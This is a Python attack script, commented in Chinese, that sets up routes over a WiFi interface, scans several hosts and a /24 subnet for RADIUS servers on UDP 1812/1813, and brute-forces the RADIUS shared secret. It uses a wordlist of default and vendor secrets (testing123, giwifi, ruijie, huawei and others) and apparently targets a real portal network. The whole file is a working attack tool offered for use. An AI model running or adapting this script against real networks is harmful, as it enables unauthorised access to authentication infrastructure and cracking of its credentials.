#!/usr/bin/env python3
"""RADIUS 服务器发现 + shared secret 爆破（UDP 1812/1813）"""
import socket, subprocess, re, sys, time, os, struct, hashlib
from concurrent.futures import ThreadPoolExecutor

BASE="/root/workspace/v4"; OUT=os.path.join(BASE,"radius.txt")
LOG=open(OUT,"a",encoding="utf-8")
def p(*a):
    s=" ".join(str(x) for x in a); print(s,flush=True); LOG.write(s+"\n"); LOG.flush()

GW="172.25.0.1"

def ip_of():
    try:
        o=subprocess.run(["ip","addr","show","wlan0"],capture_output=True,text=True).stdout
        m=re.search(r"inet (\d+\.\d+\.\d+\.\d+)",o); return m.group(1) if m else None
    except Exception: return None
def set_route():
    for c in (["ip","route","replace","172.25.0.0/16","dev","wlan0","scope","link","table","500"],
              ["ip","route","replace","10.101.0.0/24","via",GW,"dev","wlan0","table","500"],
              ["ip","route","replace","default","via",GW,"dev","wlan0","table","500"],
              ["ip","rule","del","pref","7900"],["ip","rule","del","pref","7901"],
              ["ip","rule","add","to","10.101.0.3/32","lookup","500","pref","7900"],
              ["ip","rule","add","to","172.25.0.0/16","lookup","500","pref","7901"]):
        subprocess.run(c,capture_output=True)
def ready():
    if not ip_of(): return False
    s=socket.socket(); s.settimeout(4)
    try: s.connect(("10.101.0.3",80)); return True
    except Exception: return False
    finally: s.close()

# ---------- RADIUS 报文构造 ----------
def attr(t, val):
    """TLV: Type(1) Len(1) Value"""
    if len(val) > 253: val = val[:253]
    return struct.pack(">BB", t, len(val)+2) + val

def build_access_request(username, secret, ident=1, nas_ip="10.101.0.3",
                         user_pwd=None, attrs=None):
    """构造 Access-Request (code=1)"""
    # User-Name (1), NAS-IP-Address (4), User-Password (2)
    a = attr(1, username.encode())              # User-Name
    if user_pwd is not None:
        # User-Password 加密：MD5(secret + Request Authenticator) XOR
        # 这里用空 authenticator 先占位，后面重算
        pass
    a += attr(4, socket.inet_aton(nas_ip))      # NAS-IP-Address
    if attrs:
        for t,v in attrs: a += attr(t, v)
    length = 20 + len(a)
    # 随机 16 字节 authenticator
    import os as _os
    auth = _os.urandom(16)
    if 'user_pwd' in locals() and user_pwd is not None:
        # RFC 2865 加密 User-Password
        pad = user_pwd.encode()
        if len(pad) % 16: pad += b"\x00"*(16-len(pad)%16)
        enc = b""
        prev = auth
        for i in range(0,len(pad),16):
            h = hashlib.md5(secret + prev).digest()
            blk = bytes(x^y for x,y in zip(pad[i:i+16], h))
            enc += blk
            prev = blk
        a = attr(2, enc) + a
        length = 20 + len(a)
    pkt = struct.pack(">BBH", 1, ident, length) + auth + a
    return pkt

def send_radius(host, secret, username="test", port=1812, timeout=3, nas_ip="10.101.0.3"):
    """发 Access-Request，看有没有回包。有回包 = secret 正确"""
    s=socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(timeout)
    try:
        pkt = build_access_request(username, secret, nas_ip=nas_ip, user_pwd="test123")
        s.sendto(pkt, (host, port))
        d, addr = s.recvfrom(4096)
        if len(d) < 20: return None
        code = d[0]
        # 校验 Response Authenticator 是否用这个 secret 算的
        csum_ok = False
        try:
            calc = hashlib.md5(d[:4] + b"\x00"*16 + d[20:] + secret).digest()
            csum_ok = (calc == d[4:20])
        except Exception: pass
        return {"code":code, "len":len(d), "secret_ok":csum_ok, "raw":d[:40]}
    except socket.timeout:
        return None
    except Exception as e:
        return {"err":str(e)}
    finally: s.close()

# ---------- 探测 ----------
def main():
    p(f"\n{'='*60}\nradius 探针 {time.strftime('%H:%M:%S')}")
    for _ in range(7200):
        if ready(): break
        time.sleep(2)
    else: p("等 WiFi 超时"); return
    set_route(); p(f"就绪 IP={ip_of()}")

    # ① 找 RADIUS 服务器（UDP 扫描）
    # 先用「无 secret」发垃圾包，看是否有 ICMP port unreachable 之外的反应
    CAND = ["10.101.0.3", "10.101.0.1", "10.101.0.2", "10.101.0.4",
            "172.25.0.1", "172.25.0.2"]
    p("\n=== ① RADIUS 端口探测（UDP 1812/1813）===")
    def probe_udp(host, port):
        """发一个最小 RADIUS 包，任何回包都算存活"""
        s=socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(2.5)
        try:
            pkt = build_access_request("probe", b"x", nas_ip="10.101.0.3", user_pwd="x")
            s.sendto(pkt, (host, port))
            d,_ = s.recvfrom(2048)
            return (host, port, "REPLY", len(d), d[:20])
        except socket.timeout:
            return (host, port, "timeout", 0, b"")
        except Exception as e:
            return (host, port, f"ERR {e}", 0, b"")
        finally: s.close()

    alive=[]
    for h in CAND:
        for port in (1812, 1813):
            r = probe_udp(h, port)
            mark = "🟢" if r[2]=="REPLY" else "  "
            p(f"  {mark} {h}:{port:<5} {r[2]:<10} {r[3]:>4}B  {r[4][:16].hex()}")
            if r[2]=="REPLY": alive.append((h,port))
            time.sleep(0.4)

    # ② shared secret 爆破（只对存活的目标）
    if not alive:
        p("\n  (无回包 → 可能：RADIUS 不在这些 IP / secret 不匹配会被静默丢弃)")
        p("  注意：RADIUS 对错误 secret 静默丢弃，所以 timeout 不代表不存在")

    SECRETS = ["testing123","testing","radius","secret","123456","12345678",
               "giwifi","GiWiFi","sdjsxy","portal","gportal","radtest",
               "radius_secret","shared_secret","P@ssw0rd","1234567890",
               "changeme","admin","default","key","srun","ruijie","h3c",
               "huawei","ne","netengine"]
    p(f"\n=== ② secret 爆破（{len(SECRETS)} 个，目标 {alive}）===")
    if alive:
        for host,port in alive:
            p(f"\n  --- {host}:{port} ---")
            for sec in SECRETS:
                r = send_radius(host, sec.encode(), port=port)
                if r and r.get("code"):
                    ok = r.get("secret_ok")
                    mark = "🔴 命中！" if ok else "回包但校验失败"
                    p(f"    {sec:<18} -> code={r['code']} len={r['len']} {mark}")
                    if ok:
                        p(f"         ★ secret = {sec}")
                        return
                time.sleep(0.3)
    else:
        p("  跳过（无存活目标）")

    # ③ 扩大 IP 范围（10.101.0.0/24 的常见位置）
    p("\n=== ③ 扩大扫描 10.101.0.0/24 的 1812 ===")
    def try_ip(i):
        h = f"10.101.0.{i}"
        s=socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(1.5)
        try:
            pkt = build_access_request("probe", b"x", nas_ip="10.101.0.3", user_pwd="x")
            s.sendto(pkt, (h, 1812))
            d,_=s.recvfrom(1024)
            return (h, len(d), d[:16])
        except Exception: return None
        finally: s.close()

    hits=[]
    with ThreadPoolExecutor(max_workers=30) as ex:
        for r in ex.map(try_ip, range(1,255)):
            if r: hits.append(r); p(f"  🟢 {r[0]}:1812 回包 {r[1]}B {r[2].hex()}")
    if not hits: p("  (无)")

    p(f"\nDONE {time.strftime('%H:%M:%S')}")

if __name__=="__main__":
    main()
